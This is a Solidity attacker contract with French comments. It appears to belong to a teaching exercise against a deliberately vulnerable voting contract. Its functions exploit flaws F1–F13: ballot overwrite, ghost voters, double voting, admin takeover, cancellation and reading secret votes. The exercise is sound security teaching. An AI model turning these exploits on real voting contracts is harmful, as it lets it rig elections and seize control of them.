// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

/// @notice Interface minimale : le MÊME contrat d'attaque servira contre
///         DemosVote_vulnerable (Étape 2) et DemosVote_Securise (Étape 4).
interface IDemosVote {
    function creerScrutin(string memory question, string[] memory options, uint dureeHeures) external;
    function cloturerScrutin() external;
    function prolongerVote(uint nouvellesHeures) external;
    function inscrireElecteur(address compte) external;
    function desinscrireElecteur(address compte) external;
    function voter(uint indexOption) external;
    function modifierAdministrateur(address nouveauAdmin) external;
    function annulerScrutin() external;
    function obtenirResultat(uint indexOption) external view returns (uint);
    function totalVotes() external view returns (uint);
    function administrateur() external view returns (address);
    function electeurs(address) external view returns (bool estInscrit, bool aVote, uint voteChoisi);
}

/// @notice Électeur « fantôme » : petit contrat jetable contrôlé par l'attaquant.
contract Fantome {
    function voter(IDemosVote cible, uint option) external {
        cible.voter(option);
    }
}

/// @title DemosVote_Attaquant : une fonction d'attaque par faille (F1 à F13)
/// @dev À usage pédagogique uniquement. Ne jamais déployer sur un réseau principal.
contract DemosVoteAttaquant {
    IDemosVote public cible;
    Fantome[] public fantomes;

    constructor(address _cible) {
        cible = IDemosVote(_cible);
    }

    // F1 : créer / écraser le scrutin sans être administrateur
    function attaqueF1_ecraserScrutin(string memory question, string[] memory options, uint heures) external {
        cible.creerScrutin(question, options, heures);
    }

    // F2 : recréer un scrutin avec MOINS d'options pour laisser un état incohérent
    //      (totalVotes, aVote et compteurs d'indices supérieurs non remis à zéro)
    function attaqueF2_etatIncoherent() external {
        string[] memory opts = new string[](2);
        opts[0] = "Option A";
        opts[1] = "Option B";
        cible.creerScrutin("Scrutin pirate", opts, 24);
    }

    // F3a : scrutin de durée nulle (expire immédiatement)
    function attaqueF3a_dureeNulle() external {
        string[] memory opts = new string[](2);
        opts[0] = "Oui";
        opts[1] = "Non";
        cible.creerScrutin("Scrutin expire", opts, 0);
    }

    // F3b : scrutin sans option (la clôture devient impossible : revert)
    function attaqueF3b_sansOption() external {
        string[] memory opts = new string[](0);
        cible.creerScrutin("Scrutin vide", opts, 24);
    }

    // F3c : scrutin avec n options (mesure du coût en gaz de la clôture)
    function attaqueF3c_nOptions(uint n) external {
        string[] memory opts = new string[](n);
        for (uint i = 0; i < n; i++) {
            opts[i] = "x";
        }
        cible.creerScrutin("Scrutin long", opts, 24);
    }

    // F4 / F5 : clôturer à tout moment (censure) ou rejouer la clôture
    function attaqueF4_cloturerTropTot() external {
        cible.cloturerScrutin();
    }

    // F6 : prolonger (ou raccourcir avec 0) le vote sans autorisation
    function attaqueF6_prolonger(uint heures) external {
        cible.prolongerVote(heures);
    }

    // F7 : inscrire n électeurs fantômes puis les faire voter
    function attaqueF7_creerFantomes(uint n) external {
        for (uint i = 0; i < n; i++) {
            Fantome f = new Fantome();
            fantomes.push(f);
            cible.inscrireElecteur(address(f));
        }
    }

    function attaqueF7_faireVoterFantomes(uint option) external {
        for (uint i = 0; i < fantomes.length; i++) {
            fantomes[i].voter(cible, option);
        }
    }

    // F8 : un seul électeur (ce contrat) vote n fois : s'inscrire -> voter -> recommencer
    function attaqueF8_doubleVote(uint option, uint fois) external {
        for (uint i = 0; i < fois; i++) {
            cible.inscrireElecteur(address(this)); // remet aVote = false
            cible.voter(option);
        }
    }

    // F9 : supprimer un électeur (avant ou après son vote)
    function attaqueF9_desinscrire(address victime) external {
        cible.desinscrireElecteur(victime);
    }

    // F10 : devenir administrateur
    function attaqueF10_prendreAdmin() external {
        cible.modifierAdministrateur(address(this));
    }

    // F11 : annuler le scrutin
    function attaqueF11_annuler() external {
        cible.annulerScrutin();
    }

    // F12 : lire le choix secret d'un électeur
    function attaqueF12_espionner(address electeur) external view returns (uint) {
        (, , uint choix) = cible.electeurs(electeur);
        return choix;
    }
}
